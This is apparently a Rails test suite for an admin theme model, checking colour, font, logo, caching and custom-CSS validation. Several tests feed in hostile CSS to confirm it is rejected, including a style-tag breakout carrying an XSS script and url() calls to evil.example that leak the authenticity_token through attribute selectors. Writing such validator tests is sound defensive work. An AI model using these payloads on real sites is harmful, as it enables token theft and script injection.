require 'test_helper'
require 'minitest/mock'

class AdminThemeTest < ActiveSupport::TestCase
  include FactoryBot::Syntax::Methods

  setup do
    AdminTheme.delete_all
    Rails.cache.clear
  end

  test "valid with defaults" do
    theme = build(:admin_theme)
    assert theme.valid?
  end

  test "validates hex color format" do
    theme = build(:admin_theme, primary_color: "not-a-color")
    assert_not theme.valid?
    assert theme.errors[:primary_color].any?
  end

  test "validates all color fields are hex" do
    %i[primary_color secondary_color surface_color background_color text_color sidebar_color].each do |field|
      theme = build(:admin_theme, field => "invalid")
      assert_not theme.valid?, "#{field} should require hex format"
    end
  end

  test "validates color_mode inclusion" do
    theme = build(:admin_theme, color_mode: "rainbow")
    assert_not theme.valid?
    assert theme.errors[:color_mode].any?
  end

  test "validates border_radius format" do
    theme = build(:admin_theme, border_radius: "big")
    assert_not theme.valid?
    assert theme.errors[:border_radius].any?

    theme.border_radius = "12px"
    assert theme.valid?
  end

  test "validates font_family characters" do
    theme = build(:admin_theme, font_family: "Inter; } body { display:none")
    assert_not theme.valid?
    assert theme.errors[:font_family].any?
  end

  test "font_family must be a font stack" do
    ["'Unclosed, sans-serif", "Foo's Font", "Inter,, sans-serif", "Inter</style>", ""].each do |value|
      theme = build(:admin_theme, font_family: value)
      assert_not theme.valid?, "#{value.inspect} should be rejected"
    end
  end

  test "every preset is valid as the main and the accent font, and earlier values stay valid" do
    (AdminTheme::FONT_PRESETS + ["Inter, 'Helvetica Neue', sans-serif", "'Press Start 2P', monospace"]).each do |stack|
      theme = build(:admin_theme, font_family: stack, accent_font_family: stack)
      assert theme.valid?, "#{stack.inspect}: #{theme.errors.full_messages}"
    end
  end

  test "the new presets fall back to a generic family" do
    {
      'Michroma' => 'sans-serif', 'Press Start 2P' => 'monospace', 'Space Grotesk' => 'sans-serif',
      'IBM Plex Mono' => 'monospace', 'Orbitron' => 'sans-serif', 'Barlow' => 'sans-serif'
    }.each do |name, generic|
      stack = AdminTheme::FONT_PRESETS.find { |preset| AdminTheme.font_name(preset) == name }
      assert stack, "#{name} is a preset"
      assert_equal generic, AdminTheme.font_families(stack).last
      assert AdminTheme::GOOGLE_FONT_WEIGHTS.key?(name), "#{name} has its weights listed"
    end
  end

  test "accent_font_family is optional and validated like font_family" do
    assert build(:admin_theme, accent_font_family: nil).valid?
    assert build(:admin_theme, accent_font_family: '').valid?
    assert build(:admin_theme, accent_font_family: 'Press Start 2P, monospace').valid?

    ["Inter; } body { display:none", "'Unclosed, monospace", 'Inter</style><script>'].each do |value|
      theme = build(:admin_theme, accent_font_family: value)
      assert_not theme.valid?, "#{value.inspect} should be rejected"
      assert theme.errors[:accent_font_family].any?
    end
  end

  test "accent_font is the accent font, or the main font when none is chosen" do
    theme = build(:admin_theme, font_family: 'Michroma, sans-serif', accent_font_family: 'Press Start 2P, monospace')
    assert_equal 'Press Start 2P, monospace', theme.accent_font
    theme.accent_font_family = ''
    assert_equal 'Michroma, sans-serif', theme.accent_font
    assert_equal AdminTheme::DEFAULTS[:font_family], AdminTheme::Fallback.new(**AdminTheme::DEFAULTS).accent_font
  end

  test ".css_font_stack quotes names that aren't CSS identifiers and refuses non-stacks" do
    assert_equal "'Press Start 2P', monospace", AdminTheme.css_font_stack('Press Start 2P, monospace')
    assert_equal "'Press Start 2P', monospace", AdminTheme.css_font_stack("'Press Start 2P', monospace")
    assert_equal 'IBM Plex Mono, ui-monospace, monospace', AdminTheme.css_font_stack('IBM Plex Mono, ui-monospace, monospace')
    assert_equal "'Font 1.5', -apple-system, sans-serif", AdminTheme.css_font_stack('Font 1.5, -apple-system, sans-serif')
    assert_nil AdminTheme.css_font_stack("Inter; } body {")
    assert_nil AdminTheme.css_font_stack('   ')
  end

  test ".defaults follow the table's column defaults, so a fork's migration changes them" do
    assert_equal AdminTheme::DEFAULTS.keys, AdminTheme.defaults.keys
    %w[brand_name primary_color font_family accent_font_family].each do |column|
      assert_equal AdminTheme.column_defaults[column], AdminTheme.defaults[column.to_sym]
    end
    AdminTheme.stub(:column_defaults, AdminTheme.column_defaults.merge('font_family' => 'Michroma, sans-serif')) do
      assert_equal 'Michroma, sans-serif', AdminTheme.defaults[:font_family]
    end
    AdminTheme.stub(:table_exists?, false) do
      assert_equal AdminTheme::DEFAULTS, AdminTheme.defaults
    end
  end

  test "saving the theme drops the cached copy" do
    theme = AdminTheme.current
    Rails.cache.write(AdminTheme::CACHE_KEY, 'stale theme')
    theme.update!(accent_font_family: 'Orbitron, sans-serif')
    assert_nil Rails.cache.read(AdminTheme::CACHE_KEY)
    assert_equal 'Orbitron, sans-serif', AdminTheme.current.accent_font_family
  end

  test "validates brand_name length" do
    theme = build(:admin_theme, brand_name: "a" * 101)
    assert_not theme.valid?
  end

  test "rejects dangerous custom_css" do
    theme = build(:admin_theme, custom_css: "</style><script>alert('xss')</script>")
    assert_not theme.valid?
    assert theme.errors[:custom_css].any?
  end

  test "allows safe custom_css" do
    theme = build(:admin_theme, custom_css: ".my-class { color: red; }")
    assert theme.valid?
  end

  test "rejects </style breakout regardless of case" do
    ["</STYLE><b>", "</Style ", "a { } </style"].each do |css|
      assert AdminTheme.unsafe_css?(css), "#{css.inspect} should be rejected"
    end
  end

  test "rejects @import" do
    ['@import "https://evil.example/x.css";', "@IMPORT url(/local.css);"].each do |css|
      theme = build(:admin_theme, custom_css: css)
      assert_not theme.valid?, "#{css.inspect} should be rejected"
      assert theme.errors[:custom_css].any?
    end
  end

  test "rejects external url() that could exfiltrate page data" do
    [
      'input[name="authenticity_token"][value^="a"] { background: url(https://evil.example/a); }',
      "a { background: url('//evil.example/a'); }",
      'a { background: URL( "http://evil.example/a" ); }',
      "a { background: url(javascript:alert(1)); }",
      "a { background: url(data:text/html,hi); }",
      "a { background: url(https://evil.example/a",
      'a { background: u\72l(https://evil.example/a); }',
      'a { background: image-set("https://evil.example/a" 1x); }'
    ].each do |css|
      theme = build(:admin_theme, custom_css: css)
      assert_not theme.valid?, "#{css.inspect} should be rejected"
    end
  end

  test "allows relative and data: image urls and quoted strings" do
    [
      "a { background: url(/images/bg.png); }",
      "a { background: url('assets/bg.png'); }",
      'a { background: url("data:image/png;base64,iVBORw0KGgo="); }',
      '.x::after { content: "quoted"; font-family: "DM Sans"; }'
    ].each do |css|
      theme = build(:admin_theme, custom_css: css)
      assert theme.valid?, "#{css.inspect} should be allowed: #{theme.errors.full_messages}"
    end
  end

  test "logo validation rejects svg" do
    theme = build(:admin_theme)
    theme.logo.attach(io: StringIO.new("<svg/>"), filename: "logo.svg", content_type: "image/svg+xml")
    assert_not theme.valid?
    assert theme.errors[:logo].any?
  end

  test ".current falls back to unsaved defaults when the table is missing" do
    AdminTheme.stub(:table_exists?, false) do
      theme = AdminTheme.current
      assert_not theme.persisted?
      assert_equal 'Admin', theme.brand_name
      assert_equal '#6366f1', theme.primary_color
      assert_not theme.logo.attached?
      assert_not theme.favicon.attached?
    end
    assert_equal 0, AdminTheme.count
  end

  test ".current returns singleton with defaults" do
    theme = AdminTheme.current
    assert_equal '#6366f1', theme.primary_color
    assert_equal 'Admin', theme.brand_name
    assert theme.persisted?
  end

  test ".current caches the result" do
    AdminTheme.current
    assert_equal 1, AdminTheme.count
    AdminTheme.current
    assert_equal 1, AdminTheme.count
  end

  test ".bust_cache! clears the cached theme" do
    AdminTheme.current
    AdminTheme.bust_cache!
    theme = AdminTheme.current
    assert theme.persisted?
  end

  test "singleton_guard prevents duplicate records" do
    create(:admin_theme)
    duplicate = build(:admin_theme)
    assert_raises(ActiveRecord::RecordNotUnique) { duplicate.save!(validate: false) }
  end

  test "logo validation rejects non-image" do
    theme = build(:admin_theme)
    theme.logo.attach(io: StringIO.new("not-an-image"), filename: "file.pdf", content_type: "application/pdf")
    assert_not theme.valid?
    assert theme.errors[:logo].any?
  end

  test "favicon validation rejects oversized file" do
    theme = build(:admin_theme)
    theme.favicon.attach(io: StringIO.new("x" * 600.kilobytes), filename: "big.png", content_type: "image/png")
    assert_not theme.valid?
    assert theme.errors[:favicon].any?
  end
end
